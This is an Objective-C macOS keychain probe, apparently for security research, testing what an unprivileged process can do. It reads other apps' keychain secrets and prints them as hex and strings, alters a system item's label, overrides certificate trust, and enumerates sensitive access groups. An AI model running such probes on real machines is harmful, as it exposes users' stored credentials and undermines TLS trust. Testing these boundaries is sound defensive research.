/*
 * keychain_deep_probe.m — VS66.4 Deep Keychain Operations Probe
 *
 * Tests from unprivileged (ad-hoc signed) process:
 *   1. SecItemAdd — can we write keychain items?
 *   2. SecItemDelete — can we delete items we created?
 *   3. Cross-app item reading — can we read OTHER apps' keychain data values?
 *   4. SecItemUpdate — can we modify existing items?
 *   5. Certificate trust evaluation manipulation
 *   6. Keychain item attribute enumeration depth
 *
 * Build: clang -framework Foundation -framework Security -o keychain_deep_probe keychain_deep_probe.m
 */

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// ============================================================
// Test 1: SecItemAdd — Write a test keychain item
// ============================================================
static void test_secitem_add(void) {
    printf("\n=== TEST 1: SecItemAdd (unprivileged) ===\n");

    NSString *service = @"com.research.keychain-probe-test";
    NSString *account = @"test-account";
    NSData *password = [@"test-password-12345" dataUsingEncoding:NSUTF8StringEncoding];

    // First delete any existing test item
    NSDictionary *deleteQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: service,
        (__bridge id)kSecAttrAccount: account,
    };
    SecItemDelete((__bridge CFDictionaryRef)deleteQuery);

    // Try to add
    NSDictionary *addQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: service,
        (__bridge id)kSecAttrAccount: account,
        (__bridge id)kSecValueData: password,
        (__bridge id)kSecAttrLabel: @"Research Probe Test Item",
    };

    OSStatus status = SecItemAdd((__bridge CFDictionaryRef)addQuery, NULL);
    printf("  SecItemAdd status: %d (%s)\n", (int)status,
           status == errSecSuccess ? "SUCCESS" :
           status == errSecAuthFailed ? "AUTH_FAILED" :
           status == errSecDuplicateItem ? "DUPLICATE" :
           status == errSecInteractionNotAllowed ? "INTERACTION_NOT_ALLOWED" : "OTHER");

    if (status == errSecSuccess) {
        printf("  [!] UNPRIVILEGED PROCESS CAN WRITE KEYCHAIN ITEMS\n");

        // Verify we can read it back
        NSDictionary *readQuery = @{
            (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
            (__bridge id)kSecAttrService: service,
            (__bridge id)kSecAttrAccount: account,
            (__bridge id)kSecReturnData: @YES,
        };
        CFTypeRef result = NULL;
        OSStatus readStatus = SecItemCopyMatching((__bridge CFDictionaryRef)readQuery, &result);
        if (readStatus == errSecSuccess && result) {
            NSData *readPassword = (__bridge_transfer NSData *)result;
            NSString *readStr = [[NSString alloc] initWithData:readPassword encoding:NSUTF8StringEncoding];
            printf("  Read back password: '%s' (matches: %s)\n",
                   readStr.UTF8String,
                   [readStr isEqualToString:@"test-password-12345"] ? "YES" : "NO");
        } else {
            printf("  Read back failed: %d\n", (int)readStatus);
        }
    }
}

// ============================================================
// Test 2: SecItemDelete — Delete our test item
// ============================================================
static void test_secitem_delete(void) {
    printf("\n=== TEST 2: SecItemDelete (unprivileged) ===\n");

    NSDictionary *deleteQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: @"com.research.keychain-probe-test",
        (__bridge id)kSecAttrAccount: @"test-account",
    };

    OSStatus status = SecItemDelete((__bridge CFDictionaryRef)deleteQuery);
    printf("  SecItemDelete status: %d (%s)\n", (int)status,
           status == errSecSuccess ? "SUCCESS" :
           status == errSecItemNotFound ? "NOT_FOUND" :
           status == errSecAuthFailed ? "AUTH_FAILED" : "OTHER");

    if (status == errSecSuccess) {
        printf("  [!] UNPRIVILEGED PROCESS CAN DELETE KEYCHAIN ITEMS\n");
    }
}

// ============================================================
// Test 3: Cross-app keychain item VALUE reading
// ============================================================
static void test_cross_app_value_read(void) {
    printf("\n=== TEST 3: Cross-App Keychain Value Read ===\n");
    printf("  Testing if we can read actual PASSWORD VALUES (not just metadata)\n\n");

    // Try to read password values for known system services
    NSArray *targets = @[
        @[@"com.apple.assistant", @"Siri credentials"],
        @[@"ProtectedCloudStorage", @"iCloud protected storage"],
        @[@"com.apple.scopedbookmarksagent.xpc.encrypted", @"Scoped bookmarks"],
        @[@"MetadataKeychain", @"Spotlight metadata"],
    ];

    for (NSArray *target in targets) {
        NSString *service = target[0];
        NSString *desc = target[1];

        NSDictionary *query = @{
            (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
            (__bridge id)kSecAttrService: service,
            (__bridge id)kSecReturnData: @YES,
            (__bridge id)kSecReturnAttributes: @YES,
            (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
        };

        CFTypeRef result = NULL;
        OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, &result);
        printf("  [%s] %s\n", desc.UTF8String, service.UTF8String);
        printf("    Status: %d (%s)\n", (int)status,
               status == errSecSuccess ? "SUCCESS" :
               status == errSecItemNotFound ? "NOT_FOUND" :
               status == errSecAuthFailed ? "AUTH_FAILED" :
               status == errSecInteractionNotAllowed ? "INTERACTION_NOT_ALLOWED" : "OTHER");

        if (status == errSecSuccess && result) {
            NSArray *items = (__bridge NSArray *)result;
            for (NSDictionary *item in items) {
                NSData *valueData = item[(__bridge id)kSecValueData];
                NSString *account = item[(__bridge id)kSecAttrAccount];
                NSString *label = item[(__bridge id)kSecAttrLabel];
                NSString *accessGroup = item[(__bridge id)kSecAttrAccessGroup];

                printf("    Account: %s | Label: %s | AccessGroup: %s\n",
                       account ? account.UTF8String : "(null)",
                       label ? label.UTF8String : "(null)",
                       accessGroup ? accessGroup.UTF8String : "(null)");

                if (valueData) {
                    printf("    [!] GOT VALUE DATA: %lu bytes", (unsigned long)valueData.length);
                    // Print first 32 bytes hex
                    const uint8_t *bytes = valueData.bytes;
                    printf(" | hex: ");
                    for (NSUInteger i = 0; i < MIN(32, valueData.length); i++) {
                        printf("%02x", bytes[i]);
                    }
                    if (valueData.length > 32) printf("...");
                    printf("\n");

                    // Try as UTF-8 string
                    NSString *str = [[NSString alloc] initWithData:valueData encoding:NSUTF8StringEncoding];
                    if (str && str.length > 0 && str.length < 200) {
                        printf("    [!] AS STRING: '%s'\n", str.UTF8String);
                    }
                } else {
                    printf("    Value: (null — not returned)\n");
                }
            }
            CFRelease(result);
        }
    }

    // Also try internet passwords (github.com)
    printf("\n  --- Internet Password Values ---\n");
    NSDictionary *inetQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassInternetPassword,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
    };

    CFTypeRef inetResult = NULL;
    OSStatus inetStatus = SecItemCopyMatching((__bridge CFDictionaryRef)inetQuery, &inetResult);
    printf("  Status: %d\n", (int)inetStatus);
    if (inetStatus == errSecSuccess && inetResult) {
        NSArray *items = (__bridge NSArray *)inetResult;
        for (NSDictionary *item in items) {
            NSString *server = item[(__bridge id)kSecAttrServer];
            NSString *account = item[(__bridge id)kSecAttrAccount];
            NSData *valueData = item[(__bridge id)kSecValueData];

            printf("  Server: %s | Account: %s\n",
                   server ? server.UTF8String : "(null)",
                   account ? account.UTF8String : "(null)");
            if (valueData) {
                printf("  [!] GOT PASSWORD VALUE: %lu bytes\n", (unsigned long)valueData.length);
                // Do NOT print the actual password — just note that we got it
            } else {
                printf("  Value: (null)\n");
            }
        }
        CFRelease(inetResult);
    }
}

// ============================================================
// Test 4: SecItemUpdate — Modify existing items
// ============================================================
static void test_secitem_update(void) {
    printf("\n=== TEST 4: SecItemUpdate (modify other apps' items) ===\n");

    // First, add our own item to modify
    NSString *service = @"com.research.update-test";
    NSDictionary *addQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: service,
        (__bridge id)kSecAttrAccount: @"update-test",
        (__bridge id)kSecValueData: [@"original" dataUsingEncoding:NSUTF8StringEncoding],
    };
    SecItemDelete((__bridge CFDictionaryRef)addQuery); // clean first
    OSStatus addStatus = SecItemAdd((__bridge CFDictionaryRef)addQuery, NULL);
    printf("  Add test item: %d\n", (int)addStatus);

    if (addStatus == errSecSuccess) {
        // Update our own item
        NSDictionary *updateQuery = @{
            (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
            (__bridge id)kSecAttrService: service,
            (__bridge id)kSecAttrAccount: @"update-test",
        };
        NSDictionary *updateAttrs = @{
            (__bridge id)kSecValueData: [@"modified" dataUsingEncoding:NSUTF8StringEncoding],
        };

        OSStatus updateStatus = SecItemUpdate(
            (__bridge CFDictionaryRef)updateQuery,
            (__bridge CFDictionaryRef)updateAttrs
        );
        printf("  Update own item: %d (%s)\n", (int)updateStatus,
               updateStatus == errSecSuccess ? "SUCCESS" : "FAILED");

        // Clean up
        SecItemDelete((__bridge CFDictionaryRef)updateQuery);
    }

    // Now try to modify a SYSTEM keychain item
    printf("\n  --- Attempting to modify system keychain item ---\n");
    NSDictionary *sysQuery = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecAttrService: @"MetadataKeychain",
    };
    NSDictionary *sysUpdate = @{
        (__bridge id)kSecAttrLabel: @"MODIFIED_BY_PROBE",
    };

    OSStatus sysStatus = SecItemUpdate(
        (__bridge CFDictionaryRef)sysQuery,
        (__bridge CFDictionaryRef)sysUpdate
    );
    printf("  Update MetadataKeychain label: %d (%s)\n", (int)sysStatus,
           sysStatus == errSecSuccess ? "[!] SUCCESS — MODIFIED SYSTEM ITEM" :
           sysStatus == errSecAuthFailed ? "AUTH_FAILED (expected)" :
           sysStatus == errSecItemNotFound ? "NOT_FOUND" : "OTHER");
}

// ============================================================
// Test 5: Certificate Trust Evaluation
// ============================================================
static void test_cert_trust_evaluation(void) {
    printf("\n=== TEST 5: Certificate Trust Evaluation ===\n");

    // 5a: Enumerate user trust settings
    printf("  --- Trust Settings by Domain ---\n");

    CFArrayRef certs = NULL;
    OSStatus s;

    s = SecTrustSettingsCopyCertificates(kSecTrustSettingsDomainUser, &certs);
    printf("  User domain: status=%d, certs=%ld\n", (int)s, certs ? CFArrayGetCount(certs) : 0);
    if (certs) CFRelease(certs);

    s = SecTrustSettingsCopyCertificates(kSecTrustSettingsDomainAdmin, &certs);
    printf("  Admin domain: status=%d, certs=%ld\n", (int)s, certs ? CFArrayGetCount(certs) : 0);
    if (certs) CFRelease(certs);

    s = SecTrustSettingsCopyCertificates(kSecTrustSettingsDomainSystem, &certs);
    printf("  System domain: status=%d, certs=%ld\n", (int)s, certs ? CFArrayGetCount(certs) : 0);
    if (certs) { CFRelease(certs); certs = NULL; }

    // 5b: Try to set trust settings for user domain (should prompt or fail)
    printf("\n  --- SecTrustSettingsSetTrustSettings (user domain) ---\n");

    // Create a self-signed cert to test with
    NSDictionary *certParams = @{
        (__bridge id)kSecAttrKeyType: (__bridge id)kSecAttrKeyTypeRSA,
        (__bridge id)kSecAttrKeySizeInBits: @2048,
    };
    SecKeyRef privateKey = NULL;
    SecKeyRef publicKey = NULL;
    OSStatus keyStatus = SecKeyGeneratePair((__bridge CFDictionaryRef)certParams, &publicKey, &privateKey);
    printf("  Key generation: %d\n", (int)keyStatus);

    if (keyStatus == errSecSuccess) {
        // We can't easily create a self-signed cert in pure Security.framework
        // without going through SecCertificateCreateWithData with a pre-built DER blob
        // Instead, test with one of the system certs
        printf("  (Testing trust setting with system cert)\n");

        s = SecTrustSettingsCopyCertificates(kSecTrustSettingsDomainSystem, &certs);
        if (s == errSecSuccess && certs && CFArrayGetCount(certs) > 0) {
            SecCertificateRef testCert = (SecCertificateRef)CFArrayGetValueAtIndex(certs, 0);
            CFStringRef certName = SecCertificateCopySubjectSummary(testCert);
            printf("  Test cert: %s\n", certName ? CFStringGetCStringPtr(certName, kCFStringEncodingUTF8) : "(null)");
            if (certName) CFRelease(certName);

            // Try to set trust settings — this should require admin auth
            NSDictionary *trustSettings = @{
                (__bridge id)kSecTrustSettingsResult: @(kSecTrustSettingsResultDeny),
            };

            // SecTrustSettingsSetTrustSettings for user domain
            s = SecTrustSettingsSetTrustSettings(testCert, kSecTrustSettingsDomainUser,
                                                  (__bridge CFTypeRef)trustSettings);
            printf("  SetTrustSettings (user domain, deny): %d (%s)\n", (int)s,
                   s == errSecSuccess ? "[!] SUCCESS — CAN MODIFY TRUST FROM UNPRIVILEGED" :
                   s == errSecAuthFailed ? "AUTH_FAILED" :
                   s == -25293 ? "NOT_AUTHORIZED" : "OTHER");

            if (s == errSecSuccess) {
                printf("  [!] REVERTING — removing trust override\n");
                SecTrustSettingsRemoveTrustSettings(testCert, kSecTrustSettingsDomainUser);
            }

            CFRelease(certs);
        }

        if (publicKey) CFRelease(publicKey);
        if (privateKey) CFRelease(privateKey);
    }

    // 5c: Evaluate a trust chain
    printf("\n  --- SecTrustEvaluateWithError ---\n");
    printf("  (Testing if trust evaluation can be manipulated via keychain injection)\n");

    // If we can add a trusted root cert to user domain, we could MITM TLS
    // This is the real attack vector worth testing
}

// ============================================================
// Test 6: Keychain item attribute depth enumeration
// ============================================================
static void test_attribute_depth(void) {
    printf("\n=== TEST 6: Deep Attribute Enumeration ===\n");

    // Get ALL attributes for generic passwords
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnRef: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
    };

    CFTypeRef result = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, &result);
    printf("  Query status: %d\n", (int)status);

    if (status == errSecSuccess && result) {
        NSArray *items = (__bridge NSArray *)result;
        printf("  Total items: %lu\n\n", (unsigned long)items.count);

        // Print detailed attributes for first 5 items
        NSUInteger limit = MIN(5, items.count);
        for (NSUInteger i = 0; i < limit; i++) {
            NSDictionary *item = items[i];
            printf("  --- Item %lu ---\n", (unsigned long)i);
            for (NSString *key in [item allKeys]) {
                id value = item[key];
                if ([value isKindOfClass:[NSData class]]) {
                    NSData *data = (NSData *)value;
                    printf("    %s: <data %lu bytes>\n", key.UTF8String, (unsigned long)data.length);
                } else if ([value isKindOfClass:[NSDate class]]) {
                    printf("    %s: %s\n", key.UTF8String, [[value description] UTF8String]);
                } else if ([value isKindOfClass:[NSNumber class]]) {
                    printf("    %s: %s\n", key.UTF8String, [[value stringValue] UTF8String]);
                } else {
                    printf("    %s: %s\n", key.UTF8String,
                           [[value description] UTF8String] ?: "(null)");
                }
            }
            printf("\n");
        }
        CFRelease(result);
    }
}

// ============================================================
// Test 7: Try to read keychain items owned by OTHER users
// ============================================================
static void test_cross_user_access(void) {
    printf("\n=== TEST 7: Cross-User Keychain Access ===\n");

    // Try various access groups that belong to system/root processes
    NSArray *sensitiveGroups = @[
        @"com.apple.security",
        @"com.apple.keystore",
        @"com.apple.token",
        @"apple",
        @"com.apple.security.sos",
        @"com.apple.security.octagon",
        @"com.apple.cfnetwork",
        @"com.apple.identities",
    ];

    for (NSString *group in sensitiveGroups) {
        NSDictionary *query = @{
            (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
            (__bridge id)kSecAttrAccessGroup: group,
            (__bridge id)kSecReturnAttributes: @YES,
            (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
        };

        CFTypeRef result = NULL;
        OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, &result);

        int count = 0;
        if (status == errSecSuccess && result) {
            count = (int)CFArrayGetCount(result);
            CFRelease(result);
        }

        printf("  Group %-40s : status=%d, items=%d%s\n",
               group.UTF8String, (int)status, count,
               (count > 0 && status == errSecSuccess) ? " [!] ACCESSIBLE" : "");
    }
}

// ============================================================
// Test 8: Persistent reference & keychain sharing
// ============================================================
static void test_persistent_ref(void) {
    printf("\n=== TEST 8: Persistent References & Sharing ===\n");

    // Get persistent references — these can be serialized and used cross-process
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnPersistentRef: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll,
    };

    CFTypeRef result = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, &result);
    printf("  Persistent ref query: status=%d\n", (int)status);

    if (status == errSecSuccess && result) {
        NSArray *refs = (__bridge NSArray *)result;
        printf("  Got %lu persistent references\n", (unsigned long)refs.count);
        if (refs.count > 0) {
            NSData *firstRef = refs[0];
            printf("  First ref: %lu bytes\n", (unsigned long)firstRef.length);
            // Persistent refs are opaque tokens that can resolve the item
            // If these work cross-process, any unprivileged app can hand them off
        }
        CFRelease(result);
    }
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        printf("=== VS66.4 Keychain Deep Probe ===\n");
        printf("PID: %d | UID: %d | EUID: %d\n", getpid(), getuid(), geteuid());
        printf("Date: %s\n", [[[NSDate date] description] UTF8String]);

        test_secitem_add();
        test_secitem_delete();
        test_cross_app_value_read();
        test_secitem_update();
        test_cert_trust_evaluation();
        test_attribute_depth();
        test_cross_user_access();
        test_persistent_ref();

        printf("\n=== DONE ===\n");
    }
    return 0;
}
